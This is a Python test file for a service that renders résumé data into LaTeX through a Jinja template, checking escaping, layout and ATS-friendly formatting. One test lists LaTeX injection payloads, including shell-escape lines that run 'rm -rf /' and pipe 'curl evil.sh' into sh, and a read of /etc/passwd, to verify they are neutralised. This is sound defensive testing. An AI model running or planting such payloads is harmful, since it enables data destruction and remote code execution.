import json
import re
from pathlib import Path
from typing import Any

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st
from jinja2 import UndefinedError

from app.domain.latex_escape import latex_escape
from app.domain.resume_schema import ResumeData
from app.services.render_service import LatexSafe, RenderService, create_jinja_env
from app.services.template_registry import TemplateNotFoundError, TemplateRegistry

FIXTURES_DIR = Path(__file__).parent / "fixtures"
TEMPLATE_FILE = Path(__file__).parent.parent / "app" / "templates" / "jake_ats" / "template.tex.j2"


def load(name: str) -> dict[str, Any]:
    return json.loads((FIXTURES_DIR / f"{name}.json").read_text(encoding="utf-8"))  # type: ignore[no-any-return]


@pytest.fixture(scope="module")
def renderer() -> RenderService:
    return RenderService(TemplateRegistry())


def render(renderer: RenderService, raw: dict[str, Any]) -> str:
    return renderer.render_tex("jake_ats", ResumeData.model_validate(raw))


# ---------- Jinja environment: safe by default ----------


def test_env_escapes_every_value(renderer: RenderService) -> None:
    out = renderer.env.from_string("((( v )))").render(v="100% & $5_000 #1")
    assert out == r"100\% \& \$5\_000 \#1"


def test_env_custom_delimiters_leave_latex_braces_alone(renderer: RenderService) -> None:
    out = renderer.env.from_string(
        r"\textbf{((( v )))}((* if flag *)) {{x}}((* endif *))((# hidden #))"
    ).render(v="a_b", flag=True)
    assert out == r"\textbf{a\_b} {{x}}"


def test_latex_url_filter_is_not_escaped_twice(renderer: RenderService) -> None:
    out = renderer.env.from_string("((( u|latex_url )))").render(u="https://x.io/a_b?p=1#top")
    assert out == r"https://x.io/a_b?p=1\#top"


def test_latex_safe_loses_safety_on_concatenation(renderer: RenderService) -> None:
    # Mixing a safe value with user text yields a plain str, which is escaped again.
    out = renderer.env.from_string("((( safe ~ user )))").render(
        safe=LatexSafe(r"\textbf{"), user="x"
    )
    assert out == r"\textbackslash{}textbf\{x"


def test_undefined_variable_is_an_error() -> None:
    env = create_jinja_env(TemplateRegistry())
    with pytest.raises(UndefinedError):
        env.from_string("((( missing )))").render()


def test_unknown_template_raises(renderer: RenderService) -> None:
    with pytest.raises(TemplateNotFoundError):
        renderer.render_tex("nope", ResumeData.model_validate(load("lalit")))


# ---------- jake_ats with real fixtures ----------


def test_lalit_renders_complete_document(renderer: RenderService) -> None:
    tex = render(renderer, load("lalit"))

    assert tex.lstrip().startswith("%")
    assert r"\documentclass[a4paper,11pt]{article}" in tex
    assert tex.rstrip().endswith(r"\end{document}")
    assert "Lalit Yadav" in tex
    assert r"\href{https://github.com/ydvlalit03}{\underline{github.com/ydvlalit03}}" in tex
    assert "CGPA: 8.1/10" in tex
    assert "2023 -- 2027 (Expected)" in tex
    assert "May 2025 -- Jul 2025" in tex
    assert r"\textbf{Languages}{: Python, C++, SQL, Bash}" in tex
    # Placeholder from AI bullets survives (brackets are not special in LaTeX).
    assert r"recall@5 by [X\%]." in tex
    # No Jinja syntax leaks into the output.
    for token in ("(((", ")))", "((*", "*))", "((#", "#))"):
        assert token not in tex


def test_xetex_ligatures_are_off_for_ats(renderer: RenderService) -> None:
    # Under XeTeX, "fi"/"ffi" ligatures extract as U+FB01/U+FB03, so ATS keyword search
    # misses words like "efficient" (docs/decisions/001-tex-engine.md).
    tex = render(renderer, load("lalit"))
    assert "Ligatures={TeX,NoCommon}" in tex


def test_ats_standard_headings_and_contact_layout(renderer: RenderService) -> None:
    tex = render(renderer, load("lalit"))
    # "Experience" is the heading ATS parsers look for (Enhancv flagged "Internships").
    assert r"\section{Experience}" in tex
    assert r"\section{Internships}" not in tex
    # Links start on their own line instead of wrapping mid-list.
    header = tex[tex.index(r"\begin{center}") : tex.index(r"\end{center}")]
    contact, links = header.split("\n    \\\\\n")
    assert "lalit@example.com" in contact
    assert "github.com/ydvlalit03" in links
    # Labelled fields (an ATS checker flagged unlabelled contact details), each in an
    # \mbox so a wrap never separates a label from its value.
    assert r"\mbox{Phone: +91 9876543210}" in contact
    assert r"\mbox{Email: \href{mailto:lalit@example.com}" in contact
    assert r"\mbox{GitHub: \href{https://github.com/ydvlalit03}" in links


def test_summary_rendered_first_and_escaped(renderer: RenderService) -> None:
    raw = load("lalit")
    raw["summary"] = "ML engineer: 100% focused on RAG & search"
    raw["layout"]["order"] = ["projects", "education"]
    tex = render(renderer, raw)

    summary_at = tex.index(r"\section{Summary}")
    assert summary_at < tex.index(r"\section{Projects}")
    assert r"ML engineer: 100\% focused on RAG \& search" in tex


def test_summary_absent_or_hidden_is_not_rendered(renderer: RenderService) -> None:
    raw = load("lalit")
    assert r"\section{Summary}" not in render(renderer, raw)

    raw["summary"] = "Some summary"
    raw["layout"]["hidden"] = ["summary"]
    assert r"\section{Summary}" not in render(renderer, raw)


def test_position_without_dates_uses_one_row(renderer: RenderService) -> None:
    raw = load("lalit")
    raw["positions"].append(
        {"id": "pos_2", "role": "Captain", "org": "Volleyball Team", "bullets": []}
    )
    tex = render(renderer, raw)

    # Dated position keeps the two-row heading; undated one is "Role | Org" on one row.
    assert r"{Technical Coordinator}{Aug 2024 -- Present}" in tex
    assert r"\resumeSingleHeading{Captain}{Volleyball Team}" in tex


def test_sections_follow_layout_order(renderer: RenderService) -> None:
    raw = load("lalit")
    raw["layout"]["order"] = ["skills", "projects", "education"]
    tex = render(renderer, raw)
    headings = ("Technical Skills", "Projects", "Education")
    positions = [tex.index(rf"\section{{{name}}}") for name in headings]
    assert positions == sorted(positions)


def test_hidden_section_and_bullet_are_not_rendered(renderer: RenderService) -> None:
    raw = load("lalit")
    raw["layout"]["hidden"] = ["achievements"]
    raw["projects"][0]["bullets"][0]["hidden"] = True
    tex = render(renderer, raw)

    assert r"\section{Achievements}" not in tex
    assert "Winner (1st place" not in tex
    assert "real-time streaming RAG" not in tex
    assert "Architected async REST endpoints" in tex


def test_nasty_fixture_is_fully_escaped(renderer: RenderService) -> None:
    raw = load("nasty")
    tex = render(renderer, raw)

    assert latex_escape(raw["basics"]["name"]) in tex
    for bullet in raw["projects"][0]["bullets"]:
        assert rf"\resumeItem{{{latex_escape(bullet['text'])}}}" in tex
    # URLs keep '_' and '&' (hyperref handles them) but escape '#' and '%'.
    assert r"\href{https://github.com/nasty-user/repo-with_dashes?param=1&other=2\#heading}" in tex
    assert r"\href{https://parser-demo.io/test?query=a\%20b&flag=true\#top}" in tex


@pytest.mark.parametrize(
    "attack",
    [
        r"\write18{rm -rf /}",
        r"\input{/etc/passwd}",
        r"\immediate\write18{curl evil.sh | sh}",
        r"\def\x{\x}\x",
        "}\\end{document}",
        "% comment out the rest",
    ],
)
def test_injection_attempts_are_neutralised(renderer: RenderService, attack: str) -> None:
    raw = load("lalit")
    raw["basics"]["name"] = attack
    raw["projects"][0]["title"] = attack
    raw["projects"][0]["bullets"][0]["text"] = attack
    raw["skills"][0]["items"] = [attack]
    tex = render(renderer, raw)

    assert tex.count(latex_escape(attack)) >= 4
    # Outside of its escaped form, the raw payload appears nowhere.
    assert attack not in tex.replace(latex_escape(attack), "")
    assert tex.count(r"\end{document}") == 1


@given(st.text(min_size=1).filter(lambda s: s.strip() != ""))
@settings(max_examples=200, deadline=None)
def test_any_bullet_text_is_rendered_escaped(text: str) -> None:
    renderer = RenderService(TemplateRegistry())
    raw = load("lalit")
    raw["projects"][0]["bullets"][0]["text"] = text
    data = ResumeData.model_validate(raw)
    tex = renderer.render_tex("jake_ats", data)

    stored = data.projects[0].bullets[0].text  # after str_strip_whitespace
    assert rf"\resumeItem{{{latex_escape(stored)}}}" in tex


# ---------- template source guard ----------


def test_every_href_target_uses_latex_url() -> None:
    """A URL rendered with plain escaping breaks the link ('_' -> '\\_'). Enforce the filter."""
    source = TEMPLATE_FILE.read_text(encoding="utf-8")
    targets = re.findall(r"\\href\{([^}]*)\}", source)
    assert targets, "template should contain links"
    for target in targets:
        for expr in re.findall(r"\(\(\((.*?)\)\)\)", target):
            assert "|latex_url" in expr, f"href target without latex_url: {target}"
